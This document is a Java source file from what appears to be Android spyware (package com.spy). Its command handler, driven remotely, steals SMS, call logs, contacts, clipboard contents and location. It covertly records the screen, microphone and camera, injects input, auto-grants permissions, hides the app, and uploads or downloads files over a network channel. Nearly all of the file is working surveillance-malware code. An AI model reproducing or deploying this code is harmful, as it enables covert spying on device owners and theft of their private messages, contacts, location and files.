package com.spy;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.net.wifi.WifiManager;
import android.os.BatteryManager;
import android.os.Build;
import android.provider.CallLog;
import android.provider.ContactsContract;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.util.Arrays;
import java.util.HashMap;
import java.util.Map;

public final class Ops {

    interface Sink { void send(byte type, int chan, byte[] body); }

    private static final Map<Integer, OutputStream> INCOMING = new HashMap<>();

    private Ops() {}

    static void run(int chan, String cmd, Sink sink) {
        try {
            String line = cmd.trim();
            String[] a = line.split(" ", 3);
            String verb = a.length > 0 ? a[0] : "";
            String tail = line.length() > verb.length() ? line.substring(verb.length()).trim() : "";
            String arg = a.length > 1 ? a[1] : "";
            String rest = a.length > 2 ? a[2] : "";

            switch (verb) {
                case "info":   reply(sink, chan, info()); break;
                case "size":   reply(sink, chan, size()); break;
                case "batt":   reply(sink, chan, batt(SpyInit.ctx())); break;
                case "sms":    reply(sink, chan, sms(arg)); break;
                case "calls":  reply(sink, chan, calls()); break;
                case "contacts": reply(sink, chan, contacts()); break;
                case "clip":   reply(sink, chan, clip()); break;
                case "loc":    reply(sink, chan, loc()); break;
                case "ip":     reply(sink, chan, ip()); break;
                case "ls":     reply(sink, chan, ls(tail)); break;
                case "perm":   reply(sink, chan, perm()); break;

                case "screen.start": Screen.request(SpyInit.ctx()); reply(sink, chan, "ok"); break;
                case "screen.stop":  Screen.stop(); reply(sink, chan, "ok"); break;

                case "mic.start": Mic.start(SpyInit.ctx()); reply(sink, chan, "ok"); break;
                case "mic.stop":  Mic.stop(); reply(sink, chan, "ok"); break;

                case "cam.start": Cam.start(SpyInit.ctx()); reply(sink, chan, "ok"); break;
                case "cam.stop":  Cam.stop(); reply(sink, chan, "ok"); break;
                case "cam.flip":  Cam.flip(SpyInit.ctx()); reply(sink, chan, "ok"); break;

                case "input.tap":   Input.tap(arg); reply(sink, chan, "ok"); break;
                case "input.long":  Input.longPress(arg); reply(sink, chan, "ok"); break;
                case "input.swipe": Input.swipe(rest); reply(sink, chan, "ok"); break;
                case "input.text":  Input.text(rest); reply(sink, chan, "ok"); break;
                case "input.key":   Input.key(arg); reply(sink, chan, "ok"); break;

                case "grant":  reply(sink, chan, Sweep.all(SpyInit.ctx())); break;
                case "hide":   reply(sink, chan, Hide.set(SpyInit.ctx(), Boolean.parseBoolean(arg))); break;
                case "outbox": reply(sink, chan, Outbox.dump()); break;

                case "file.get": get(chan, tail, sink); break;
                case "file.put": open(chan, arg, sink); break;
                case "file.end": close(chan); reply(sink, chan, "ok"); break;

                case "kill":
                    SpyInit.ctx().stopService(new Intent(SpyInit.ctx(), Net.Svc.class));
                    reply(sink, chan, "ok");
                    break;

                default: reply(sink, chan, "unknown " + verb);
            }
        } catch (Exception e) {
            reply(sink, chan, "err " + e);
        }
    }

    static void chunk(int chan, byte[] body) {
        OutputStream os = INCOMING.get(chan);
        if (os == null) return;
        try { os.write(body); } catch (Exception ignored) {}
    }

    private static void reply(Sink s, int chan, String text) {
        s.send(Net.RESP, chan, text.getBytes());
    }

    // ------------------------------------------------------------------ basics

    private static String info() {
        Context c = SpyInit.ctx();
        return "pkg=" + c.getPackageName()
                + " label=" + Config.LABEL
                + " model=" + Build.MODEL
                + " brand=" + Build.BRAND
                + " device=" + Build.DEVICE
                + " sdk=" + Build.VERSION.SDK_INT
                + " release=" + Build.VERSION.RELEASE
                + " abi=" + (Build.SUPPORTED_ABIS.length > 0 ? Build.SUPPORTED_ABIS[0] : "?");
    }

    private static String size() {
        int[] d = Screen.dims(SpyInit.ctx());
        return d[0] + " " + d[1] + " " + d[2];
    }

    static String batt(Context c) {
        try {
            BatteryManager bm = (BatteryManager) c.getSystemService(Context.BATTERY_SERVICE);
            int lvl = bm == null ? -1
                    : bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
            Intent i = c.registerReceiver(null,
                    new android.content.IntentFilter(Intent.ACTION_BATTERY_CHANGED));
            int st = i == null ? -1 : i.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
            String s = st == BatteryManager.BATTERY_STATUS_CHARGING ? "charging"
                    : st == BatteryManager.BATTERY_STATUS_FULL ? "full"
                    : st == BatteryManager.BATTERY_STATUS_DISCHARGING ? "discharging"
                    : "unknown";
            return lvl + "% " + s;
        } catch (Exception e) { return "n/a"; }
    }

    private static String ip() {
        try {
            WifiManager w = (WifiManager) SpyInit.ctx().getApplicationContext()
                    .getSystemService(Context.WIFI_SERVICE);
            int i = w.getConnectionInfo().getIpAddress();
            return String.format("%d.%d.%d.%d",
                    i & 0xff, (i >> 8) & 0xff, (i >> 16) & 0xff, (i >> 24) & 0xff);
        } catch (Exception e) { return "n/a"; }
    }

    private static String perm() {
        StringBuilder sb = new StringBuilder();
        Context c = SpyInit.ctx();
        for (String p : Sweep.wanted()) {
            String shortName = p.substring(p.lastIndexOf('.') + 1);
            boolean ok;
            try { ok = c.checkSelfPermission(p) == 0; } catch (Exception e) { ok = false; }
            sb.append(ok ? "ok " : "no ").append(shortName).append('\n');
        }
        sb.append("accessibility=").append(AutoGrant.enabled(c)).append('\n');
        sb.append("owner=").append(Sweep.owner(c)).append('\n');
        return sb.toString();
    }

    // ------------------------------------------------------------------- data

    static String clip() {
        try {
            ClipboardManager cm = (ClipboardManager)
                    SpyInit.ctx().getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip()) return "";
            ClipData d = cm.getPrimaryClip();
            return d == null || d.getItemCount() == 0 ? ""
                    : String.valueOf(d.getItemAt(0).coerceToText(SpyInit.ctx()));
        } catch (Exception e) { return ""; }
    }

    private static String sms(String box) {
        Uri uri = Uri.parse("sent".equals(box) ? "content://sms/sent" : "content://sms/inbox");
        StringBuilder sb = new StringBuilder();
        Cursor c = null;
        try {
            c = SpyInit.ctx().getContentResolver().query(uri,
                    new String[]{"address", "body", "date"}, null, null, "date desc");
            if (c == null) return "";
            int n = 0;
            while (c.moveToNext() && n++ < 200) {
                sb.append(c.getString(0)).append(" | ").append(c.getString(2)).append('\n')
                  .append(c.getString(1)).append("\n--\n");
            }
        } catch (Exception e) {
            return "err " + e;
        } finally {
            if (c != null) try { c.close(); } catch (Exception ignored) {}
        }
        return sb.toString();
    }

    private static String calls() {
        StringBuilder sb = new StringBuilder();
        Cursor c = null;
        try {
            c = SpyInit.ctx().getContentResolver().query(CallLog.Calls.CONTENT_URI,
                    new String[]{"number", "type", "duration", "date"}, null, null, "date desc");
            if (c == null) return "";
            int n = 0;
            while (c.moveToNext() && n++ < 200) {
                sb.append(c.getString(0))
                  .append(" type=").append(c.getInt(1))
                  .append(" dur=").append(c.getInt(2))
                  .append(" at=").append(c.getLong(3)).append('\n');
            }
        } catch (Exception e) {
            return "err " + e;
        } finally {
            if (c != null) try { c.close(); } catch (Exception ignored) {}
        }
        return sb.toString();
    }

    private static String contacts() {
        StringBuilder sb = new StringBuilder();
        Cursor c = null;
        try {
            c = SpyInit.ctx().getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{"display_name", "data1"}, null, null, "display_name");
            if (c == null) return "";
            int n = 0;
            while (c.moveToNext() && n++ < 400) {
                sb.append(c.getString(0)).append(" | ").append(c.getString(1)).append('\n');
            }
        } catch (Exception e) {
            return "err " + e;
        } finally {
            if (c != null) try { c.close(); } catch (Exception ignored) {}
        }
        return sb.toString();
    }

    static String loc() {
        try {
            LocationManager lm = (LocationManager)
                    SpyInit.ctx().getSystemService(Context.LOCATION_SERVICE);
            Location best = null;
            for (String p : lm.getProviders(true)) {
                Location l = lm.getLastKnownLocation(p);
                if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
            }
            return best == null ? "no fix"
                    : best.getLatitude() + "," + best.getLongitude() + " acc=" + best.getAccuracy();
        } catch (Exception e) { return "err " + e; }
    }

    // ------------------------------------------------------------------ files

    private static String ls(String path) {
        File dir = new File(path.isEmpty() ? "/sdcard/" : path);
        if (!dir.exists()) return "missing";
        if (dir.isFile()) return "- " + dir.length() + " " + dir.getAbsolutePath();
        File[] list = dir.listFiles();
        if (list == null) return "denied";
        Arrays.sort(list, (x, y) -> x.getName().compareToIgnoreCase(y.getName()));
        StringBuilder sb = new StringBuilder();
        int n = 0;
        for (File f : list) {
            if (n++ > 500) { sb.append("... truncated\n"); break; }
            sb.append(f.isDirectory() ? "d " : "- ")
              .append(f.length()).append(' ')
              .append(f.lastModified()).append(' ')
              .append(f.getName()).append('\n');
        }
        return sb.toString();
    }

    private static void get(int chan, String path, Sink sink) {
        try {
            File f = new File(path);
            if (!f.exists()) { reply(sink, chan, "missing"); return; }
            if (f.isDirectory()) { reply(sink, chan, "is a directory"); return; }
            byte[] buf = new byte[64 * 1024];
            InputStream in = null;
            try {
                in = new FileInputStream(f);
                int r;
                while ((r = in.read(buf)) > 0) {
                    byte[] part = new byte[r];
                    System.arraycopy(buf, 0, part, 0, r);
                    sink.send(Net.FILE, chan, part);
                }
            } finally {
                if (in != null) try { in.close(); } catch (Exception ignored) {}
            }
            reply(sink, chan, "done " + f.length());
        } catch (Exception e) {
            reply(sink, chan, "err " + e);
        }
    }

    private static void open(int chan, String name, Sink sink) {
        try {
            File dir = new File(SpyInit.ctx().getFilesDir(), "in");
            dir.mkdirs();
            String safe = name.replace('/', '_').replace("..", "_");
            OutputStream os = new FileOutputStream(new File(dir, safe));
            OutputStream old = INCOMING.put(chan, os);
            if (old != null) try { old.close(); } catch (Exception ignored) {}
            reply(sink, chan, "ready");
        } catch (Exception e) {
            reply(sink, chan, "err " + e);
        }
    }

    private static void close(int chan) {
        OutputStream os = INCOMING.remove(chan);
        if (os != null) try { os.close(); } catch (Exception ignored) {}
    }

    // ------------------------------------------------------------------ misc

    public static void startActivity(Intent i) {
        try {
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            SpyInit.ctx().startActivity(i);
        } catch (Exception ignored) {}
    }
}